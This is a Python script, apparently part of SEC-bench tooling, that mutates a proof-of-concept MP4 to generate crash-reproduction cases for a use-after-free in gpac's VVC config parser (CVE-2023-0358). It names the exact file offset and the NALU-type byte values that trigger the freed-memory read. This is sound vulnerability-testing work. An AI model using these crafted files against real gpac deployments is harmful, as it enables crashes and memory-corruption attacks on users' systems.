#!/usr/bin/env python3
"""Generate VVC-config NALU-type cases for gpac.cve-2023-0358.

Usage: python3 vvctype_make_cases.py POC OUTDIR

POC is the SEC-bench poc.mp4. The crash is in gf_odf_vvc_cfg_read_bs: the
first NALU param array of the vvcC box has NALU type 22 (invalid), so the
default branch of the switch frees ar and the base then reads ar->type.
The array[0] header byte is file offset 1005 (confirmed by the entry-log
build VVCTYPE-ENTRY pos=1006); its low 5 bits are the NALU type, the top
bit is array_completeness and bits 6-5 are reserved (0x60 in the PoC). Each
case sets that byte to 0x60 | type, keeping completeness 0 and reserved 3,
so only the NALU type changes. Valid types keep ar (no free); every other
type in 0..31 frees ar and is a use-after-free read on the base build.

Writes OUTDIR/<name>.mp4 and prints a manifest line per case:
<name> <type> <valid|invalid>. The PoC is copied unchanged as poc.mp4.
"""
import shutil
import sys
from pathlib import Path

TYPE_OFF = 1005
VALID = {12, 13, 14, 15, 16, 23, 24}  # OPI, DEC_PARAM, VID_PARAM, SEQ_PARAM, PIC_PARAM, SEI_PREFIX, SEI_SUFFIX

# name -> NALU type; chosen to cover the switch branches and their boundaries
CASES = {
    "t00_invalid": 0,
    "t11_invalid_below": 11,   # just below valid OPI (12)
    "t12_opi": 12,             # valid, special (nalucount=1 branch)
    "t13_dec_param": 13,       # valid, special (nalucount=1 branch)
    "t14_vid_param": 14,       # valid, non-special
    "t15_seq_param": 15,       # valid, non-special
    "t16_pic_param": 16,       # valid, upper edge of the 12..16 run
    "t17_invalid_gap": 17,     # just above PIC_PARAM
    "t22_invalid_poc": 22,     # the PoC's own type
    "t23_sei_prefix": 23,      # valid
    "t24_sei_suffix": 24,      # valid, highest valid type
    "t25_invalid_above": 25,   # just above SEI_SUFFIX
    "t31_invalid_max": 31,     # largest 5-bit value
}


def main():
    poc, outdir = Path(sys.argv[1]), Path(sys.argv[2])
    outdir.mkdir(parents=True, exist_ok=True)
    base = bytearray(poc.read_bytes())
    orig = base[TYPE_OFF]
    assert orig & 0x1f == 22, f"byte@{TYPE_OFF} low5 is {orig & 0x1f}, expected 22"
    top = orig & 0xe0  # keep completeness + reserved bits (0x60)
    shutil.copyfile(poc, outdir / "poc.mp4")
    print(f"poc 22 {'valid' if 22 in VALID else 'invalid'}")
    for name, t in CASES.items():
        b = bytearray(base)
        b[TYPE_OFF] = top | t
        (outdir / f"{name}.mp4").write_bytes(b)
        print(f"{name} {t} {'valid' if t in VALID else 'invalid'}")


if __name__ == "__main__":
    main()
